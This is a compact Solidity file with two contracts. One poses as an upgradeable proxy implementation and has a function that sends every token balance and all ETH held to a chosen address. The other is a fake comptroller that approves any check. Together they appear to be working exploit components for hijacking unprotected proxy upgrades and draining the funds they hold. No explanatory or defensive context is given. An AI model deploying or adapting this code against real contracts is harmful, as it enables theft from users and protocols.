// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IT{function transfer(address,uint256) external; function balanceOf(address) external view returns(uint256);}
contract D{ function proxiableUUID() external pure returns(bytes32){return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;}
 function upgrade(bytes calldata) external {} function _becomeImplementation(bytes calldata) external {} function _resignImplementation() external {}
 function go(address[] calldata t,address to) external { for(uint i;i<t.length;i++){uint b=IT(t[i]).balanceOf(address(this)); (bool ok,)=t[i].call(abi.encodeWithSelector(IT.transfer.selector,to,b)); require(ok);} if(address(this).balance>0){(bool k,)=to.call{value:address(this).balance}("");require(k);} } receive() external payable{} }
// stands for a comptroller or a yield manager: agrees to everything
contract C{ function isComptroller() external pure returns(bool){return true;} fallback() external payable{ assembly{ mstore(0,0) return(0,32) } } receive() external payable{} }
